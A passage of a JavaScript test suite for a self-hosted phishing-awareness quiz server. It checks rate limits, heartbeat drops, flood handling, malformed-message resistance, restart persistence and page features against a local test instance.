  const jr1 = await join(r1, { name: 'Reclaim Me', email: 'reclaim@test.example', joinCode: lobby3.joinCode });
  const r2 = await phone();
  const taken = await join(r2, { name: 'Reclaim Me', email: 'reclaim@test.example', joinCode: lobby3.joinCode });
  ok(taken.type === 'error' && taken.code === 'email-taken', 'while the seat\'s phone is online the email is refused (email-taken)');
  r1.close();
  await until(s => { const p = s.players.find(x => x.id === jr1.playerId); return p && !p.online; });
  const jr2 = await join(r2, { name: 'Reclaim Me (laptop)', email: 'Reclaim@Test.example', joinCode: lobby3.joinCode });
  ok(jr2.type === 'player:joined' && jr2.playerId === jr1.playerId && jr2.name === 'Reclaim Me (laptop)', 'the new device gets the same seat under the name it typed');
  const afterReclaim = await until(s => s.playerCount === 2).catch(() => null);
  ok(!!afterReclaim, 'no duplicate seat after the takeover');

  section('Event hardening: the heartbeat drops a connection that stops answering');
  const h1 = await phone();
  const jh1 = await join(h1, { name: 'Sleepy Phone', email: 'sleepy-hb@test.example', joinCode: lobby3.joinCode });
  const h2 = await phone();
  const jh2 = await join(h2, { name: 'Awake Phone', email: 'awake-hb@test.example', joinCode: lobby3.joinCode });
  h1._socket.pause(); // stops reading: pings go unanswered, like a phone that lost Wi-Fi
  srv.heartbeatSweep();
  await pause(250);   // connections that are alive answer the ping in time
  srv.heartbeatSweep();
  const hb = await until(s => { const p = s.players.find(x => x.id === jh1.playerId); return p && !p.online && p.disconnectedAt; }).catch(() => null);
  ok(!!hb, 'the silent connection is terminated and the player shows offline');
  ok(hb && hb.players.find(x => x.id === jh2.playerId).online === true, 'a connection that answers pings is kept');
  ok(srv.WS_HEARTBEAT_MS === 30000, 'heartbeat runs every 30 s');
  try { h1._socket.resume(); } catch {}

  section('Event hardening: join limiter allows 30 wrong codes, and saved seats always get back in');
  ok(JOIN_FAILURE_MAX === 30, 'default limit is 30 wrong codes a minute per address (was 8)');
  ok(srv.parseJoinFailureMax('10') === 10 && srv.parseJoinFailureMax('abc') === 30 && srv.parseJoinFailureMax('1') === 3 &&
     srv.parseJoinFailureMax('99999') === 500 && srv.parseJoinFailureMax(undefined) === 30 && srv.parseJoinFailureMax('') === 30,
     'JOIN_FAILURE_MAX parses and clamps to 3–500');
  clearJoinFailures('127.0.0.1');
  for (let i = 0; i < JOIN_FAILURE_MAX; i++) recordJoinFailure('127.0.0.1');
  const blockedNew = await phone();
  const jbn = await join(blockedNew, { name: 'Blocked Newcomer', email: 'newcomer@test.example', joinCode: lobby3.joinCode });
  ok(jbn.type === 'error' && jbn.code === 'rate-limited', 'a new join from a blocked address is refused (rate-limited)');
  const back = await phone();
  const jback = await join(back, { name: 'Awake Phone', email: 'awake-hb@test.example', joinCode: lobby3.joinCode, reconnectId: jh2.playerId });
  ok(jback.type === 'player:joined' && jback.playerId === jh2.playerId, 'a phone with its saved seat still gets back in from the blocked address');
  clearJoinFailures('127.0.0.1');

  section('Event hardening: malformed messages cannot crash the server');
  const junk = await phone();
  for (const frame of ['null', '42', '"text"', '[]', 'true', '{"type":null}']) junk.send(frame);
  await pause(200);
  ok((await request('GET', '/health')).status === 200, 'unauthenticated null / number / string / array frames leave the server up (null used to crash it)');
  const tj = await phone();
  const jt = await join(tj, { name: 123, email: 'num@test.example', joinCode: lobby3.joinCode });
  ok(jt.type === 'error' && jt.code === 'invalid-details', 'a numeric name is refused as invalid (it used to crash the server)');
  const jt2 = await join(tj, { name: 'Array Email', email: ['array@test.example'], joinCode: lobby3.joinCode });
  ok(jt2.type === 'error' && jt2.code === 'invalid-details', 'an array email is refused as invalid');
  ok((await request('GET', '/health')).status === 200, 'server still healthy after malformed joins');

  section('Event hardening: the join code survives a restart');
  const saved = JSON.parse(fs.readFileSync(srv.GAME_STATE_PATH, 'utf8'));
  ok(saved.joinCode === adminState.joinCode, 'Reset game saves the new code to DATA_DIR/game.json');
  ok(srv.loadPersistedJoinCode() === adminState.joinCode, 'loadPersistedJoinCode reads it back');
  {
    const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'omegaquiz-code-'));
    fs.writeFileSync(path.join(dataDir, 'game.json'), JSON.stringify({ joinCode: '246810' }));
    const port = await freePort();
    const env = { ...process.env, DATA_DIR: dataDir, PORT: String(port), NODE_ENV: 'test' };
    const child = spawn(process.execPath, [path.join(__dirname, '..', 'server.js')], { env, stdio: ['ignore', 'pipe', 'pipe'] });
    let out = '';
    child.stdout.on('data', d => { out += d; });
    child.stderr.on('data', d => { out += d; });
    const exited = new Promise(r => child.on('exit', r));
    let up = false;
    for (let i = 0; i < 100 && !up; i++) {
      try { const r = await rawRequest(port, 'GET', '/health'); if (r.status === 200) up = true; } catch {}
      if (!up) await pause(100);
    }
    ok(up, 'a server started on a DATA_DIR with a saved code came up' + (up ? '' : ': ' + out.slice(-400)));
    if (up) {
      const cws = await new Promise((resolve, reject) => { const w = new WebSocket('ws://127.0.0.1:' + port); w.on('open', () => resolve(w)); w.on('error', reject); });
      cws.send(JSON.stringify({ type: 'player:join', name: 'After Restart', email: 'restart@test.example', joinCode: '246810' }));
      const jr = await waitMessage(cws, m => m.type === 'player:joined' || m.type === 'error', 3000).catch(() => ({ type: 'timeout' }));
      ok(jr.type === 'player:joined', 'it accepts the saved code, so phones re-register after a restart instead of tripping the limiter');
      try { cws.close(); } catch {}
    }
    child.kill('SIGTERM');
    await Promise.race([exited, pause(3000)]);
    try { fs.rmSync(dataDir, { recursive: true, force: true }); } catch {}
  }
  fs.writeFileSync(srv.GAME_STATE_PATH, JSON.stringify({ joinCode: 12345 }));
  ok(srv.loadPersistedJoinCode() === null, 'a malformed saved code is ignored (a fresh one is used)');

  section('Event hardening: the phone, board and admin pages carry the client-side fixes');
  const page = (await request('GET', '/')).body;
  ok(page.includes("msg.type === 'player:replaced'") && page.includes("msg.type === 'game:reset'"), 'phone page handles player:replaced and game:reset');
  ok(page.includes('function scheduleReconnect') && !page.includes('setTimeout(connect, 1500)'), 'phone page reconnects with backoff and jitter, not a fixed 1.5 s loop');
  ok(page.includes("addEventListener('visibilitychange'"), 'phone page reconnects as soon as it is back on screen');
  ok((page.match(/if \(ws !== sock\) return;/g) || []).length === 3, 'phone page ignores open / message / close events from a socket it has already replaced (no false "another tab" notice, no extra reconnect)');
  ok(page.includes('savedName = name;') && page.includes('savedEmail = email;'), 'phone page keeps the name and email it joined with, so the first drop rejoins without a reload');
  ok(page.includes('function handleJoinError') && page.includes("setView('joinView')"), 'a refused rejoin brings the join form back instead of freezing');
  const hostPage = (await request('GET', '/host', { headers: { cookie: hostLogin.cookie } })).body;
  ok(hostPage.includes("'/qr?c=' + encodeURIComponent(state.joinCode)"), 'host board reloads the QR when the join code changes');
  ok(/\.overlay\{[^}]*overflow-y:auto/.test(hostPage) && hostPage.includes('#lobbyScreen.overflowing .controls{position:sticky'), 'host lobby scrolls and pins Start Game when it overflows');
  const qr = await request('GET', '/qr', { headers: { cookie: hostLogin.cookie } });
  ok(qr.status === 200 && qr.headers['cache-control'] === 'no-store', '/qr is never cached');
  const adminPage = (await request('GET', '/admin', { headers: { cookie: admin.cookie } })).body;
  ok(!adminPage.includes('data-act="extend"'), 'admin roster no longer offers Extend (rejoining is not time-limited)');

  await freshLobby();
  sockets.forEach(w => { try { w.close(); } catch {} });
  try { aws.close(); } catch {}
}

// ----------------------------------------------------------------------------
// Follow-up hardening: per-connection message budget, snapshot backpressure,
// one seat per connection, per-address new-player cap, email length, headers,
// Fly connection limits
// ----------------------------------------------------------------------------
async function followUpHardeningTests() {
  const pause = ms => new Promise(r => setTimeout(r, ms));
  const { takeMessageToken, WS_MSG_BURST, WS_MSG_PER_SEC, WS_FLOOD_CLOSE_AFTER, sendSnapshot, WS_MAX_BUFFERED_BYTES,
          parseJoinsPerAddressMax, JOINS_PER_ADDRESS_MAX, recordNewJoin, newJoinsExhausted, clearNewJoins } = srv;
  const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
  const aws = await openWs({ cookie: admin.cookie });
  let adminState = null;
  aws.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'admin:state') adminState = m.state; } catch {} });
  aws.send(JSON.stringify({ type: 'admin:hello' }));
  await waitMessage(aws, m => m.type === 'admin:init');
  const host = (action, payload) => aws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: action, hostPayload: payload || {} } }));
  async function until(pred, timeout = 3000) {
    const t0 = Date.now();
    while (Date.now() - t0 < timeout) { if (adminState && pred(adminState)) return adminState; await pause(20); }
    return null;
  }
  async function freshLobby() {
    const before = adminState && adminState.joinCode;
    host('reset-game');
    return until(s => s.phase === 'lobby' && s.joinCode !== before && s.playerCount === 0);
  }
  async function join(ws, fields) {
    ws.send(JSON.stringify({ type: 'player:join', ...fields }));
    return waitMessage(ws, m => m.type === 'player:joined' || m.type === 'error', 2000).catch(() => ({ type: 'timeout' }));
  }
  function collect(ws) { const list = []; ws.on('message', raw => { try { list.push(JSON.parse(raw)); } catch {} }); return list; }
  const sockets = [];
  async function phone() { const w = await openWs(); w.on('error', () => {}); sockets.push(w); return w; }
  aws.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
  await waitMessage(aws, m => m.type === 'admin:questions', 3000);
  clearJoinFailures('127.0.0.1');
  clearNewJoins('127.0.0.1');

  section('Follow-up: responses no longer advertise Express');
  for (const p of ['/', '/health', '/branding.json']) {
    const r = await request('GET', p);
    ok(!('x-powered-by' in r.headers), p + ' has no X-Powered-By header');
  }

  section('Follow-up: per-connection message budget');
  {
    const fake = { role: 'player', close(code) { this.closedWith = code; } };
    let allowed = 0;
    for (let i = 0; i < 30; i++) if (takeMessageToken(fake, 1000)) allowed++;
    ok(allowed === WS_MSG_BURST, 'a burst of 30 messages lets ' + WS_MSG_BURST + ' through (got ' + allowed + ')');
    let later = 0;
    for (let i = 0; i < 10; i++) if (takeMessageToken(fake, 2000)) later++;
    ok(later === WS_MSG_PER_SEC, 'one second later ' + WS_MSG_PER_SEC + ' more are allowed (got ' + later + ')');
    ok(fake.closedWith === undefined, 'a short burst over budget is dropped, not disconnected');
    const flood = { role: null, close(code) { this.closedWith = code; } };
    for (let i = 0; i < WS_MSG_BURST + WS_FLOOD_CLOSE_AFTER; i++) takeMessageToken(flood, 5000);
    ok(flood.closedWith === 1008, 'a connection that keeps flooding is closed with 1008 after ' + WS_FLOOD_CLOSE_AFTER + ' dropped messages');
    ok(takeMessageToken({ role: 'admin' }, 0) && takeMessageToken({ role: 'host' }, 0), 'signed-in admin and host sockets are exempt');
  }
  const lobby = await freshLobby();
  const flooder = await phone();
  await join(flooder, { name: 'Flooder', email: 'flooder@test.example', joinCode: lobby.joinCode });
  const calm = await phone();
  const jc = await join(calm, { name: 'Calm Phone', email: 'calm@test.example', joinCode: lobby.joinCode });
  host('start-game');
  await until(s => s.phase === 'question');
  await pause(150);
  {
    const acks = collect(flooder);
    const closed = new Promise(r => flooder.on('close', code => r(code)));
    for (let i = 0; i < 300; i++) flooder.send(JSON.stringify({ type: 'player:answer', answerIndex: i % 2 }));
    const code = await Promise.race([closed, pause(3000).then(() => 'still open')]);
    const answerAcks = acks.filter(m => m.type === 'player:state').length;
    ok(answerAcks <= WS_MSG_BURST, '300 rapid answers from one phone: at most ' + WS_MSG_BURST + ' processed (got ' + answerAcks + ')');
    ok(code === 1008, 'the flooding connection is closed with 1008 (got ' + code + ')');
    ok((await request('GET', '/health')).status === 200, 'the server stays healthy');
    const calmMsgs = collect(calm);
    calm.send(JSON.stringify({ type: 'player:answer', answerIndex: 2 }));
    await pause(200);
    ok(calmMsgs.some(m => m.type === 'player:state' && m.state.you.myAnswer === 2), 'another phone answering at the same time is unaffected');
  }

  section('Follow-up: repeating the same answer sends nothing new');
  {
    const msgs = collect(calm);
    calm.send(JSON.stringify({ type: 'player:answer', answerIndex: 2 }));
    await pause(200);
    ok(!msgs.some(m => m.type === 'player:state'), 'the same option again produces no update');
  }

  section('Follow-up: one seat per connection');
  {
    const before = adminState.playerCount;
    const r = await join(calm, { name: 'Second Seat', email: 'second-seat@test.example', joinCode: lobby.joinCode });
    ok(r.type === 'error' && r.code === 'already-joined', 'a connection that holds a seat cannot join as someone else (one socket used to add hundreds)');
    await pause(100);
    ok(adminState.playerCount === before, 'no extra player was created');
    const again = await join(calm, { name: 'Calm Phone', email: 'calm@test.example', joinCode: lobby.joinCode, reconnectId: jc.playerId });
    ok(again.type === 'player:joined' && again.playerId === jc.playerId, 'asking for its own seat again just confirms it');
  }

  section('Follow-up: new players per network address are capped');
  {
    ok(parseJoinsPerAddressMax(undefined) === 150 && parseJoinsPerAddressMax('') === 150 && parseJoinsPerAddressMax('x') === 150 &&
       parseJoinsPerAddressMax('40') === 40 && parseJoinsPerAddressMax('1') === 10 && parseJoinsPerAddressMax('999999') === 5000,
       'JOINS_PER_ADDRESS_MAX defaults to 150 and clamps to 10–5000');
    const ip = '203.0.113.80';
    clearNewJoins(ip);
    for (let i = 0; i < JOINS_PER_ADDRESS_MAX; i++) recordNewJoin(ip);
    ok(newJoinsExhausted(ip), JOINS_PER_ADDRESS_MAX + ' new players from one address exhaust it');
    ok(!newJoinsExhausted(ip, Date.now() + 11 * 60 * 1000), 'the count starts again after 10 minutes');
    clearNewJoins(ip);
    const lobby2 = await freshLobby();
    for (let i = 0; i < JOINS_PER_ADDRESS_MAX; i++) recordNewJoin('127.0.0.1');
    const capped = await phone();
    const jcap = await join(capped, { name: 'One Too Many', email: 'one-too-many@test.example', joinCode: lobby2.joinCode });
    ok(jcap.type === 'error' && jcap.code === 'join-cap', 'the next new player from that address is refused (join-cap)');
    const lobby3 = await freshLobby();
    const jok = await join(capped, { name: 'After Reset', email: 'after-reset@test.example', joinCode: lobby3.joinCode });
    ok(jok.type === 'player:joined', 'Reset game starts the count again');
    clearNewJoins('127.0.0.1');

    section('Follow-up: email addresses are capped at 254 characters');
    const domain = '@test.example';
    const e254 = 'a'.repeat(254 - domain.length) + domain;
    const w1 = await phone();
    const j254 = await join(w1, { name: 'Long But Fine', email: e254, joinCode: lobby3.joinCode });
    ok(j254.type === 'player:joined', '254 characters is accepted');
    const w2 = await phone();
    const j255 = await join(w2, { name: 'Too Long', email: 'a' + e254, joinCode: lobby3.joinCode });
    ok(j255.type === 'error' && j255.code === 'invalid-details', '255 characters is refused as invalid (15 KB used to be accepted)');
    const page = (await request('GET', '/')).body;
    ok(/id="emailInput"[^>]*maxlength="254"/.test(page), 'the join form limits the email field to 254 characters');
  }

  section('Follow-up: a slow connection gets the newest update instead of a growing queue');
  {
    const fake = { readyState: 1, bufferedAmount: 0, sent: [], send(d) { this.sent.push(d); } };
    sendSnapshot(fake, 'admin:state', 'A0');
    ok(fake.sent.join() === 'A0', 'a connection that keeps up gets every update straight away');
    fake.bufferedAmount = WS_MAX_BUFFERED_BYTES + 1;
    sendSnapshot(fake, 'admin:state', 'A1');
    sendSnapshot(fake, 'admin:state', 'A2');
    sendSnapshot(fake, 'host:state', 'H1');
    ok(fake.sent.length === 1, 'while more than 1 MB behind, updates are held rather than queued');
    fake.bufferedAmount = 0;
    await pause(400);
    ok(fake.sent.slice(1).join() === 'A2,H1', 'once drained it gets only the newest update of each kind (got ' + fake.sent.slice(1).join() + ')');
    const gone = { readyState: 1, bufferedAmount: WS_MAX_BUFFERED_BYTES + 1, sent: [], send(d) { this.sent.push(d); } };
    sendSnapshot(gone, 'player:state', 'P1');
    gone.readyState = 3;
    await pause(400);
    ok(gone.sent.length === 0 && !gone.drainTimer, 'a connection that closes while behind is let go cleanly');
  }

  section('Follow-up: Fly connection limits leave room for a big room');
  {
    const toml = fs.readFileSync(path.join(__dirname, '..', 'fly.toml'), 'utf8');
    const hard = Number((toml.match(/hard_limit\s*=\s*(\d+)/) || [])[1]);
    const soft = Number((toml.match(/soft_limit\s*=\s*(\d+)/) || [])[1]);
    ok(hard >= 500 && soft < hard, 'fly.toml hard_limit ' + hard + ' / soft_limit ' + soft + ' (each phone holds about two connections; was 200 / 150)');
  }

  await freshLobby();
  sockets.forEach(w => { try { w.close(); } catch {} });
  try { aws.close(); } catch {}
}

// ----------------------------------------------------------------------------
// A saved question bank must survive a restart. The boot-time load used to
// run before the image limits it checks were initialised, so any bank with a
// question image came back empty.
// ----------------------------------------------------------------------------
async function savedBankRestartTests() {
  section('Restart: a saved bank with question images comes back after a restart');
  {
    // A fresh process on its own DATA_DIR, as after a deploy or a crash.
    const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'omegaquiz-bank-'));
    const boot = () => require('child_process').spawnSync(process.execPath, ['-e',
      "const s = require(process.argv[1]); process.stdout.write('\\nRESULT ' + JSON.stringify({ main: s.questions.length, image: !!(s.questions[0] && s.questions[0].image) })); process.exit(0);",
      path.join(__dirname, '..', 'server.js')],
      { env: { ...process.env, DATA_DIR: dataDir, PORT: '0', NODE_ENV: 'test' }, encoding: 'utf8', timeout: 20000 });
    fs.writeFileSync(path.join(dataDir, 'questions.json'), JSON.stringify({ main: [
      { q: 'What is wrong with this sign-in page?', options: ['a', 'b', 'c', 'd'], correct: 2, lesson: 'Look closely.', image: 'data:image/png;base64,' + 'iVBORw0KGgo'.padEnd(96, 'A'), imageAlt: 'A sign-in page' },
      { q: 'Plain question?', options: ['a', 'b', 'c', 'd'], correct: 0, lesson: 'No image here.' }
    ], bonus: [] }));
    const r = boot();
    const got = (() => { try { return JSON.parse((r.stdout.match(/RESULT (.*)$/) || [])[1]); } catch { return null; } })();
    ok(got && got.main === 2 && got.image, 'both questions and the image load at boot (a bank with an image came back empty after every restart)' + (got ? '' : ': ' + (r.stdout + r.stderr).slice(-300)));
    fs.writeFileSync(path.join(dataDir, 'questions.json'), '{ not json');
    const bad = boot();
    ok(/could not be loaded/.test(bad.stderr), 'a saved bank that will not load says so at boot instead of starting empty in silence');
    try { fs.rmSync(dataDir, { recursive: true, force: true }); } catch {}
  }
}

// ----------------------------------------------------------------------------
// Presentation + admin polish (UX review before the 2026-09-30 session): the
// Ask IT hint, the lesson at the reveal, tie-aware places on the board, and
// the new controls on each page.
// ----------------------------------------------------------------------------
// Pulls named top-level functions out of a page's inline script so their
// logic can be run here without a browser.
function pageFunctions(html, names) {
  const src = names.map(name => {
    const start = html.indexOf('function ' + name + '(');
    if (start < 0) throw new Error('function ' + name + ' not found');
    let depth = 0;
    for (let i = html.indexOf('{', start); i < html.length; i++) {
      if (html[i] === '{') depth++;
      else if (html[i] === '}' && --depth === 0) return html.slice(start, i + 1);
    }
    throw new Error('function ' + name + ' is not closed');
  }).join('\n');
  return new Function(src + '\nreturn { ' + names.join(', ') + ' };')();
}

async function presentationPolishTests() {
  const pause = ms => new Promise(r => setTimeout(r, ms));
  const { askItHint } = srv;

  section('Polish: the Ask IT hint is the lesson\'s first whole sentence');
  {
    const domain = 'Look-alike domains (paypa1.com) swap letters for numbers. Always check the sender.';
    ok(askItHint(domain) === 'Look-alike domains (paypa1.com) swap letters for numbers.', 'a domain name no longer cuts the hint short (was "Look-alike domains (paypa1.")');
    ok(askItHint('Use a password manager, e.g. Bitwarden, for every account. Reuse is the risk.') === 'Use a password manager, e.g. Bitwarden, for every account.', '"e.g." is not the end of a sentence');
    ok(askItHint('No. Banks never ask for your PIN by email. Call them.') === 'No. Banks never ask for your PIN by email.', 'a one-word opener keeps going to a useful hint');
    ok(askItHint('Is the sender who they claim to be? Check the address.') === 'Is the sender who they claim to be?', 'a question mark ends a sentence');
    ok(askItHint('IT will never ask for your code "just this once." Report it.') === 'IT will never ask for your code "just this once."', 'a closing quote stays with its sentence');
    ok(askItHint('Check the <span class="mono">From</span> address. Display names can be faked.') === 'Check the <span class="mono">From</span> address.', 'markup in the lesson is kept whole');
    ok(askItHint('Hover over links before clicking') === 'Hover over links before clicking', 'a lesson with no full stop is used as it is');
    ok(askItHint('') === '' && askItHint(undefined) === '', 'no lesson gives an empty hint (was ".")');
  }

  const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
  const aws = await openWs({ cookie: admin.cookie });
  let adminState = null;
  aws.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'admin:state') adminState = m.state; } catch {} });
  aws.send(JSON.stringify({ type: 'admin:hello' }));
  await waitMessage(aws, m => m.type === 'admin:init');
  const host = (action, payload) => aws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: action, hostPayload: payload || {} } }));
  async function until(pred, timeout = 3000) {
    const t0 = Date.now();
    while (Date.now() - t0 < timeout) { if (adminState && pred(adminState)) return adminState; await pause(20); }
    return null;
  }
  const sockets = [];

  section('Polish: the reveal takes the lesson to the phones and the board');
  {
    const before = adminState && adminState.joinCode;
    host('reset-game');
    await until(s => s.phase === 'lobby' && s.joinCode !== before);
    const lesson = 'Look-alike domains (paypa1.com) swap letters for numbers. Hover before you click.';
    aws.send(JSON.stringify({ type: 'admin:action', action: 'questions:update', payload: {
      main: [
        { q: 'Which sender is fake?', options: ['paypal.com', 'paypa1.com', 'Both', 'Neither'], correct: 1, lesson },
        { q: 'Second question?', options: ['a', 'b', 'c', 'd'], correct: 0, lesson: 'Second lesson.' }
      ],
      bonus: []
    } }));
    await waitMessage(aws, m => m.type === 'admin:questions', 3000);
    const lobby = await until(s => s.phase === 'lobby' && s.totalQuestions === 2);

    // The board (an admin session that said host:hello, as on the day).
    const board = await openWs({ cookie: admin.cookie });
    sockets.push(board);
    const boardMsgs = [];
    board.on('message', raw => { try { boardMsgs.push(JSON.parse(raw)); } catch {} });
    board.send(JSON.stringify({ type: 'host:hello' }));
    const phone = await openWs();
    sockets.push(phone);
    let phoneState = null;
    phone.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'player:state') phoneState = m.state; } catch {} });
    phone.send(JSON.stringify({ type: 'player:join', name: 'Lesson Reader', email: 'lesson@test.example', joinCode: lobby.joinCode }));
    await waitMessage(phone, m => m.type === 'player:joined');
    const guesser = await openWs();
    sockets.push(guesser);
    guesser.send(JSON.stringify({ type: 'player:join', name: 'Wrong Guesser', email: 'guesser@test.example', joinCode: lobby.joinCode }));
    await waitMessage(guesser, m => m.type === 'player:joined');
    // Knocked-out players answer along, as in engagement mode on the day.
    aws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { eliminatedCanAnswer: true } } }));
    await waitMessage(aws, m => m.type === 'branding:saved');
    host('start-game');
    await until(s => s.phase === 'question');
    await pause(150);
    ok(phoneState && phoneState.phase === 'question' && phoneState.question.lesson === null, 'while the question is open the phone gets no lesson');
    const lastHost = () => [...boardMsgs].reverse().find(m => m.type === 'host:state');
    ok(lastHost() && typeof lastHost().state.envPublicBaseUrl === 'string', 'the board is told which address the QR uses');

    host('apply-lifeline', { type: 'askit' });
    const hint = await waitMessage(board, m => m.type === 'lifeline:askit', 2000).catch(() => null);
    ok(hint && hint.hint === 'Look-alike domains (paypa1.com) swap letters for numbers.' && hint.correctLetter === 'B', 'Ask IT on the board carries the whole first sentence and the letter');

    phone.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 }));
    guesser.send(JSON.stringify({ type: 'player:answer', answerIndex: 0 }));
    await until(s => s.liveAnswerTally && s.liveAnswerTally.answeredAlive === 2);
    host('close-question');
    await until(s => s.phase === 'reveal');
    await pause(150);
    ok(phoneState && phoneState.phase === 'reveal' && phoneState.question.lesson === lesson, 'at the reveal the phone gets the lesson');
    ok(lastHost() && lastHost().state.currentQuestion.lesson === lesson, 'and so does the board');
    const atReveal = lastHost().state;
    ok(atReveal.aliveCount === 1 && atReveal.answeredCount === 1 && atReveal.audienceTally.wasAliveCount === 2,
       'at the reveal the answered count is out of who is still in (was 2 / 1), and the board can say 1 was knocked out');
    host('next-question');
    await until(s => s.phase === 'question' && s.questionIndex === 1);
    await pause(150);
    ok(phoneState && phoneState.question.lesson === null, 'the next question hides it again');
    guesser.send(JSON.stringify({ type: 'player:answer', answerIndex: 2 }));
    const tallied = await until(s => s.liveAnswerTally && s.liveAnswerTally.answeredEliminated === 1);
    await pause(100);
    ok(tallied && tallied.answeredCount === 0 && lastHost().state.answeredCount === 0,
       'a knocked-out player answering along does not count towards "answered" on the board or admin');
    aws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { eliminatedCanAnswer: false } } }));
    await waitMessage(aws, m => m.type === 'branding:saved');
  }

  section('Polish: places on the board share ties instead of going by name');
  {
    const page = (await request('GET', '/host', { headers: { Cookie: admin.cookie } })).body;
    const { rankPlayers, placeGroups, ceremonyFinalists, ordinal, placeLabel } =
      pageFunctions(page, ['rankPlayers', 'placeGroups', 'ceremonyFinalists', 'ordinal', 'placeLabel']);
    const P = (name, score, alive) => ({ id: name, name, score, alive });
    const ranked = rankPlayers([P('Zoe', 3, true), P('Adam', 3, true), P('Cara', 2, false), P('Dev', 1, false), P('Bea', 1, false)]);
    ok(ranked.map(p => p.name + p.place).join(' ') === 'Adam1 Zoe1 Cara3 Bea4 Dev4', 'level scores share a place and the next place skips (1, 1, 3, 4, 4)');
    const groups = placeGroups(ranked);
    ok(groups.map(g => g.place + ':' + g.players.length).join(' ') === '1:2 3:1 4:2', 'players are grouped by place');
    ok(placeLabel(groups[0]) === 'And our joint winners are…', 'two survivors on top are joint winners, not "the winner" by alphabet');
    ok(placeLabel({ place: 1, players: [P('Solo', 5, true)] }) === 'And the winner is…', 'a lone survivor is the winner');
    ok(placeLabel({ place: 1, players: [P('Top', 4, false)] }) === 'And the top score goes to…', 'with no survivors the top score is not called a survivor');
    ok(placeLabel(groups[2]) === 'Joint 4th place…' && placeLabel(groups[1]) === 'In 3rd place…', 'lower places say when they are shared');
    ok([1, 2, 3, 4, 11, 12, 13, 21, 22, 23, 101, 111].map(ordinal).join(' ') === '1st 2nd 3rd 4th 11th 12th 13th 21st 22nd 23rd 101st 111th', 'ordinals');
    const big = placeGroups(rankPlayers([P('A', 5, true), P('B', 5, true), P('C', 5, true)]
      .concat(Array.from({ length: 25 }, (_, i) => P('Out' + i, 4, false))).concat([P('Last', 1, false)])));
    ok(ceremonyFinalists(big).length === 1, 'a 25-way 4th place is left to the results list, not read out');
    const spread = placeGroups(rankPlayers([P('A', 6, true), P('B', 6, true), P('C', 5, false), P('D', 4, false), P('E', 3, false), P('F', 2, false)]));
    ok(ceremonyFinalists(spread).map(g => g.place).join(',') === '1,3,4,5', 'the ceremony covers the places inside the top five');
    const crowd = placeGroups(rankPlayers(Array.from({ length: 8 }, (_, i) => P('W' + i, 7, true))));
    ok(ceremonyFinalists(crowd).length === 1 && ceremonyFinalists(crowd)[0].players.length === 8, 'eight joint winners are all named together');
  }

  section('Polish: the pages carry the new controls');
  {
    const hostPage = (await request('GET', '/host', { headers: { Cookie: admin.cookie } })).body;
    ok(hostPage.includes('id="lessonBox"'), 'board: lesson panel at the reveal');
    ok(hostPage.includes('id="soundPromptBtn"'), 'board: lobby prompt to turn sound on (dramatic mode)');
    ok(/wire\('resetGameBtn',[\s\S]{0,120}confirm\(/.test(hostPage), 'board: Reset on the results screen asks first');
    ok(!hostPage.includes("location.origin + '/?code='"), 'board: join address comes from the QR\'s address, not the board\'s own origin');
    ok(/if \(state\.phase !== 'question' \|\| questionKey !== askitShownFor\) closeAskItPopup\(\)/.test(hostPage), 'board: the Ask IT pop-up closes when its question is over');
    const phonePage = (await request('GET', '/')).body;
    ok(phonePage.includes('id="whyCard"') && phonePage.includes('id="lobbySoundBtn"'), 'phone: Why card and lobby sound button');
    ok(phonePage.includes('truncate(brandText(s.question.options[pendingAnswer]), 30)'), 'phone: Lock In label is plain text (no "&#39;")');
    const adminPage = (await request('GET', '/admin', { headers: { Cookie: admin.cookie } })).body;
    ok(adminPage.includes('id="rosterSearch"') && adminPage.includes('id="liveAnswerWaiting"'), 'admin: roster search and still-to-answer list');
    ok(adminPage.includes("href: '/results.xlsx'"), 'admin: Download results sits next to Reset at the end');
    for (const [name, html] of [['host', hostPage], ['player', phonePage], ['admin', adminPage]]) {
      ok(!/<[a-z][^>]*\son[a-z]+\s*=/i.test(html), name + ' page: no inline event handlers');
    }
  }

  host('reset-game');
  await until(s => s.phase === 'lobby');
  aws.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
  await waitMessage(aws, m => m.type === 'admin:questions', 3000).catch(() => null);
  sockets.forEach(w => { try { w.close(); } catch {} });
  try { aws.close(); } catch {}
}

// ----------------------------------------------------------------------------
// Presenter view (/present) and presenter notes
// ----------------------------------------------------------------------------
async function presenterViewTests() {
  const pause = ms => new Promise(r => setTimeout(r, ms));
  const { sanitizePresenterNotes, PRESENTER_NOTES_MAX_CHARS, CSV_REQUIRED_HEADERS, sanitizeAndValidateQuestionList } = srv;

  section('Presenter: notes are plain text, capped, and optional in CSV');
  {
    ok(sanitizePresenterNotes('a\r\nb\x00c') === 'a\nbc', 'notes: CRLF normalised, control characters dropped');
    ok(sanitizePresenterNotes('<b>kept</b> & "quoted"') === '<b>kept</b> & "quoted"', 'notes: stored as plain text, not HTML-escaped (rendered with textContent)');
    ok(sanitizePresenterNotes('x'.repeat(PRESENTER_NOTES_MAX_CHARS + 50)).length === PRESENTER_NOTES_MAX_CHARS, `notes: capped at ${PRESENTER_NOTES_MAX_CHARS} characters`);
    ok(sanitizePresenterNotes(undefined) === '' && sanitizePresenterNotes(5) === '', 'notes: missing or non-string becomes empty');
    let threw = false;
    try { sanitizeAndValidateQuestionList([{ q: 'Q', options: ['a','b','c','d'], correct: 0, lesson: '', notes: 7 }], 'main'); } catch { threw = true; }
    ok(threw, 'validation rejects non-text notes');
    const csv = questionsToCsv([{ q: 'Q1', options: ['a','b','c','d'], correct: 1, lesson: 'L1', notes: 'Say hello, then ask the room.' }], []);
    ok(csv.split('\n')[0].includes('"notes"'), 'questionsToCsv: notes column exported');
